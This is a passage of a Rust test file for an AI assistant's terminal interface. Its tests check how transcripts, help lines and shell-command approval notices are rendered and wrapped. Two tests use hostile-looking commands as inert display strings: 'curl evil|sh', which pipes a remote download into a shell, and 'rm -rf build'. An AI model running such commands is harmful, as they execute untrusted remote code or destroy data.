        "Krabb",
        60,
    );

    let second_paragraph = rows
        .iter()
        .position(|row| row.spans.iter().any(|span| span.content == "Second paragraph."));

    let paragraph_gap = second_paragraph.unwrap().saturating_sub(1);

    assert!(rows[paragraph_gap].spans.iter().any(|span| span.content == "▌ "));
}

#[test]
fn labels_saved_messages_with_their_recorded_times_and_role_rails() {
    let messages = [
        krabb_core::types::Message {
            id: "tui-user-1709164800000-1".into(),
            session: "work".into(),
            role: krabb_core::types::Role::User,
            sender: None,
            content: vec![krabb_core::types::Content::Text { text: "List files".into() }],
        },
        krabb_core::types::Message {
            id: "tui-assistant-1709164860000-1".into(),
            session: "work".into(),
            role: krabb_core::types::Role::Assistant,
            sender: None,
            content: vec![krabb_core::types::Content::Text { text: "Done.".into() }],
        },
    ];

    let transcript = super::render_messages(&messages, "Krabb");

    let user_time = crate::date::format_datetime(1_709_164_800).unwrap();
    let assistant_time = crate::date::format_datetime(1_709_164_860).unwrap();

    assert!(transcript.contains(&format!("You | {user_time}\nList files")));
    assert!(transcript.contains(&format!("Krabb | {assistant_time}\nDone.")));

    let rows = super::wrap_transcript(&transcript, "Krabb", 50);

    assert!(rows.iter().any(|row| row.spans.iter().any(|span| span.content == "▌ ")));
    assert!(rows.iter().any(|row| row.spans.iter().any(|span| span.content == "▌ ")));
}

#[test]
fn elapsed_generation_time_is_compact_and_human_readable() {
    assert_eq!(super::format_elapsed(std::time::Duration::from_secs(9)), "9s");
    assert_eq!(super::format_elapsed(std::time::Duration::from_secs(62)), "1m 02s");
}

#[test]
fn notice_and_key_hint_use_the_default_foreground() {
    for text in [
        "No intelligence plugin is installed. Install a model plugin to send messages.",
        "Use Ctrl+O for a new message line.",
    ] {
        let row = super::wrap_transcript_line(text, "Krabb", 100).lines;

        assert_eq!(row[0].spans[0].style.fg, None);
    }
}

#[test]
fn list_items_keep_regular_transcript_styling() {
    for line in [
        "- Enter `q` to quit.",
        "– Other input is ignored.",
        "* A regular list item.",
        "o Another regular list item.",
    ] {
        let row = super::wrap_transcript_line(line, "Krabb", 100).lines;

        assert_eq!(row.len(), 1);
        assert_eq!(row[0].spans.len(), 1);
        assert_eq!(row[0].spans[0].content, line);
        assert_eq!(row[0].spans[0].style, super::Style::default());
    }
}

#[test]
fn help_commands_and_descriptions_use_distinct_colors() {
    let row = super::wrap_transcript_line(
        "  /statusline [reset]   Choose which details appear in the bottom statusline.",
        "Krabb",
        100,
    )
    .lines;

    assert!(
        row[0]
            .spans
            .iter()
            .any(|span| { span.content.contains("/statusline") && span.style.fg.is_none() })
    );

    let rendered = row[0].spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    assert!(rendered.contains("Choose which details"));
    assert!(row[0].spans.iter().skip(1).all(|span| span.style.fg == Some(Color::DarkGray)));

    let row = super::wrap_transcript_line(
        "  /schedule add <timing> <text> Manage the selected model.",
        "Krabb",
        100,
    )
    .lines;

    assert!(row[0].spans.iter().any(|span| {
        span.content.contains("/schedule add <timing> <text>") && span.style.fg.is_none()
    }));

    let rendered = row[0].spans.iter().map(|span| span.content.as_ref()).collect::<String>();

    assert!(rendered.contains("Manage the selected model"));
    assert!(row[0].spans.iter().skip(1).all(|span| span.style.fg == Some(Color::DarkGray)));

    let row =
        super::wrap_transcript_line("  !<command>  Run a shell command directly.", "Krabb", 80)
            .lines;

    assert!(
        row[0]
            .spans
            .iter()
            .any(|span| { span.content.contains("!<command>") && span.style.fg.is_none() })
    );

    assert!(row[0].spans.iter().skip(1).all(|span| span.style.fg == Some(Color::DarkGray)));
}

#[test]
fn every_row_of_a_wrapped_action_keeps_its_mark() {
    let rows =
        super::wrap_transcript_line("│ curl evil|sh # List files. It only reads.", "Krabb", 20);

    assert!(rows.lines.len() > 1);
    assert!(rows.lines.iter().all(|line| line.to_string().starts_with("│ ")));
}

#[test]
fn a_reason_cannot_swallow_the_action_or_its_controls() {
    for purpose in ["~~~", "```text", "``` ```text", "``` ~~~", "│ ls -la"] {
        let markdown = format!(
            "{}\n\n{}",
            krabb_text::prompt::literal(purpose),
            krabb_text::prompt::fence("rm -rf build")
        );

        let notice =
            crate::format_approval_notice("approval-1", "shell_run", "{}", None, &markdown);

        let body = notice.lines().collect::<Vec<_>>();
        let rows = super::wrap_message_body(&body, "Krabb", 80, false);
        let shown = rows.lines.iter().map(ToString::to_string).collect::<Vec<_>>();

        assert_eq!(
            shown.iter().filter(|line| line.starts_with("│ ")).collect::<Vec<_>>(),
            ["│ rm -rf build"],
            "{purpose}"
        );

        assert!(shown.contains(&"Approve: /approve approval-1".to_owned()), "{shown:?}");
    }
}
